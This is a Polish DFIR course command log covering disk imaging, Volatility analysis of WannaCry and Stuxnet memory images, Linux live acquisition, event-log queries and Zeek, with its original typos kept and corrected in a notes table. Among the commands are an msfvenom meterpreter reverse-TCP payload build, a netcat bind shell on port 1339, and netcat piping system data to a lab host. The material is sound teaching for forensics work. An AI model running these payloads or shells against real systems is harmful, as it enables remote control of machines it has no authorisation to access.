# Oryginalne polecenia DFIR & Threat Hunting

Rejestr poleceń z zajęć z zachowaniem oryginalnej pisowni, parametrów, adresów, nazw plików, cudzysłowów i literówek. Bloki `text` są zapisem historycznym, a nie zweryfikowanymi skryptami do automatycznego uruchomienia. Etykiety `win:` i `lin:` nie są częścią poleceń; zapis linków Markdown w dwóch poleceniach `git clone` również został zachowany. Pracuj wyłącznie na autoryzowanych maszynach laboratoryjnych i kopiach dowodów; nie uruchamiaj całego katalogu poleceń naraz. Wersje poprawione i dodatkowe przykłady znajdują się w [Command Reference](commands.md).

## Akwizycja dysku

[Powiązana teoria](../04-data-acquisition/disk-imaging.md)

```text
lsblk
mkdir /mnt/F
sudo su
mount /dev/sdc1 /mnt/F
dd if=/dev/sdb of=/mnt/F/capture.dd bs=4096 cpnv=sync,noerror
```

## Konfiguracja sieci i SSH

[Powiązana teoria](../08-linux-forensics/live-acquisition.md)

```text
win: ipconfig /release
ipconfig /renew
lin: sudo su
dhclient -r
dhclient
service ssh start
```

## Transfer zrzutu RAM i identyfikacja obrazu

[Powiązana teoria](../04-data-acquisition/memory-capture.md)

```text
pscp.exe -P 22 memdump.mem sansforensics@10.0.4.20:/tmp
vol.py imageinfo -f memdump.mem
sysdm.cpl
```

## NTFS, MFT, PowerForensics i podpis skryptu

[Powiązana teoria](../06-windows-dead/ntfs-mft.md)

```text
dir /r
install-module -Name PowerForensics
get-forensicalternatedatastream
get-forensicpartitiontable -path \\.\PHYSICALDRIVE1
$mft = get-forensicfilerecord -volumename \\.\E:
$deleted = $mft | where-object {$_.Deleted -like 'True'}
$xampp = $mft | where-object {$_.FullName -like 'E:\xampp\*'}
$xampp.count
$xampp | group-Object {$_.FNModifiedTime.ToString('yyyy-MM-dd')}
$xampp_filtered = $xampp | where-object {$_.FNModifiedTime.ToString('yyyy-MM-dd') -eq '2015-09-03'}
Set-AuthenticodeSignature
```

## E01, EWF, TSK i ekstrakcja MFT

[Powiązana teoria](../06-windows-dead/ads-carving.md)

```text
pscp.exe -P 22 desktop_E01.E01 sansforensics@10.0.4.20:\tmp
pscp.exe -P 22 desktop_E01.E01 sansforensics@10.0.4.20:/tmp
ewfmount desktop_E01.E01 /mnt/ewf_mount/
mmls /mnt/ewf_mount/ewf1
icat -o 128 /mnt/ewf_mount/ewf1 0 > rawMFT1.mft
analyzeMFT.py -f rawMFT1.mft -o parsed_MFT.csv
```

## WannaCry — analiza RAM

[Powiązana teoria](../07-memory-analysis/volatility.md)

```text
vol.py imageinfo -f wcry.vmem
vol.py pslilt -f wcry.vmem --profile=WinXPSP2x86
vol.py pstree -f wcry.vmem --profile=WinXPSP2x86
vol.py psxview -f wcry.vmem --profile=WinXPSP2x86
vol.py psscan -f wcry.vmem --profile=WinXPSP2x86
vol.py connscan -f wcry.vmem --profile=WinXPSP2x86
vol.py sockets -f wcry.vmem --profile=WinXPSP2x86
strings wcry.vmem | egrep -e ^http://
```

## Stuxnet — analiza RAM

[Powiązana teoria](../07-memory-analysis/volatility.md)

```text
apt update
apt install firefox
vol.py pstre -f stuxnet.vmem --profile=WinXPSP2x86
vol.py pstre -f stuxnet.vmem --profile=WinXPSP2x86 | grep -P "lsass.exe|" --color
vol.py dlllist -f stuxnet.vmem -p 680 --profile=WinXPSP2x86
vol.py dlllist -f stuxnet.vmem -p 680 --profile=WinXPSP2x86 | wc -l
vol.py malfind -f stuxnet.vmem --profile=WinXPSP2x86 -p 868
vol.py malfind -f stuxnet.vmem --profile=WinXPSP2x86 -p 868 --dump-dir stux
md5sum stux/*.dmp
```

## Linux — pozyskiwanie danych przez statyczne binaria

[Powiązana teoria](../08-linux-forensics/live-acquisition.md)

```text
git clone [https://github.com/static-linux/static-binaries-i386](https://github.com/static-linux/static-binaries-i386)
cd static-binaries-i386
rm *.src
sudo apt install net-tools
sudo ssh service start
scp RescueCD.iso adam@10.0.2.15:/home/adam/Desktop
scp RescueCD.iso adam@10.0.2.15:/home/adam/Pulpit
ls -al
sudo mount -o loop,ro RescueCD.iso /mnt
ls -al. /mnt
nc -lp 1337 > net1.txt
/mnt/busybox-1.23.2/bin/netstat -ant | /mnt/netcat-0.7.1/netcat -c 10.0.2.11 1337
/mnt/lsof-4.88/lsof -n -P -l
sudo /mnt/lsof-4.88/lsof -n -P -l
sudo /mnt/lsof-4.88/lsof -n -P -l | /mnt/netcat-0.7.1/netcat -c 10.0.2.11 1337
```

## Linux — analiza obrazu Hacked.dd

[Powiązana teoria](../08-linux-forensics/filesystem.md)

```text
unrar x DFIR-08-L2\ Hacked.rar
for inode in $(ils -f ext4 -o 2048 Hacked.dd | awk -F "|" '{print $1}'); do ffind -f ext4 -o 2048 Hacked.dd $inode; done
for jnode in $(jls -f ext4 -o 2048 Hacked.dd | grep -v Unallocated | awk -F: '{print $1}'); dp jcat -f ext4 -o 2048 Hacked.dd $jnode | strings; echo -e "\n----$jnode----\n"; done
```

## Linux — ćwiczenie z analizą procesu

[Powiązana teoria](../08-linux-forensics/memory-process.md)

```text
cp /bin/nc /tmp/bindshell
./bindshell -lnvp 1339 > /dev/null &
cp exe /tmp/recovered
md5sum recovered
md5sum /bin/nc
sudo apt install binutils
strings environ
```

## Analiza zdarzeń Windows

[Powiązana teoria](../09-log-analysis/windows-linux-logs.md)

```text
Get-EventLog -LogName Security | Where-Object {$_.Message -like "*failure*"} | Select-Object -Property TimeGenerated
LogParser.exe -i:EVT -o:csv "SELECT * FROM Security.evtx WHERE EventID = '4624'and Message like '%Logon Type: 3%'" > success_logins_net.csv
```

## Bulk Extractor

[Powiązana teoria](../10-dfir-simulation/investigation-ctf.md)

```text
bulk_extractor MEMORY.DMP -o Results
cd bulk_extractor MEMORY.DMP -o Results
```

## Obliczanie MD5

[Powiązana teoria](../12-static-malware/static-analysis.md)

```text
certutil -hashfile ExeFile.exe MD5
```

## Próbka demonstracyjna do analizy malware

[Powiązana teoria](../13-dynamic-malware/sandbox.md)

```text
msfvenom -p windows/x64/meterpreter/reverse_tcp lhost=eth0 lport=1337 -f exe -o reverse.exe
```

## Zeek — instalacja i analiza DNS

[Powiązana teoria](../14-network-forensics/zeek.md)

```text
sudo apt-get install cmake make gcc g++ flex libfl-dev bison libpcap-dev libssl-dev python3 python3-dev swig zlib1g-dev
sudo apt-get install python3-git python3-semantic-version
git clone --recurse-submodules [https://github.com/zeek/zeek](https://github.com/zeek/zeek)
./configure
make
make install
export PATH=/usr/local/zeek/bin:$PATH
cat dns.log | zeek-cut ts id.resp_h query | sort -k2,2
```

## Uwagi techniczne (oddzielone od zapisu oryginalnego)

| Zapis oryginalny | Uwaga |
|---|---|
| `cpnv=sync,noerror` | Literówka: parametr `dd` to `conv=sync,noerror`. Przed obrazowaniem potwierdź urządzenia źródłowe i docelowe. |
| `pslilt` | Nazwa pluginu Volatility 2 to `pslist`. |
| `pstre` | Nazwa pluginu Volatility 2 to `pstree`. |
| `sudo ssh service start` | Typowa składnia uruchomienia usługi na Debianie to `sudo service ssh start`. |
| `ls -al. /mnt` | Kropka w zestawie opcji jest literówką; typowo `ls -al /mnt`. |
| `; dp jcat` | W pętli Bash słowo kluczowe to `do`, nie `dp`. |
| `'4624'and` | Dla czytelności oraz zgodności parsera należy oddzielić `AND` spacjami. |
| `cd bulk_extractor MEMORY.DMP -o Results` | `cd` służy do zmiany katalogu, a nie uruchamiania bulk_extractor. |
| `grep -P "lsass.exe\|"` | Alternatywa z pustą gałęzią dopasowuje także linie bez szukanego procesu; dodatkowo kropka w regex nie jest literalna. |
| `pscp ... :\tmp` | Dla zdalnego katalogu Linux używa się `/tmp`; oba warianty zachowano powyżej. |
| `git clone` z odnośnikiem Markdown | W terminalu użyj samego adresu URL, nie składni `[tekst](URL)` ani spacji nierozdzielającej. |
| `Set-AuthenticodeSignature` | Sama nazwa polecenia, bez wymaganych argumentów. |
| `get-forensicalternatedatastream` | Bez konkretnej ścieżki zakres operacji zależy od wersji i parametrów modułu. |

Polecenia Volatility z `--profile` dotyczą historycznej wersji Volatility 2. Nazwy plików, interfejsów, kont i adresy IP odpowiadają środowisku ćwiczeniowemu, nie uniwersalnej konfiguracji. Nie zweryfikowano wykonania powyższych poleceń.

[Spis wiedzy](../index.md)
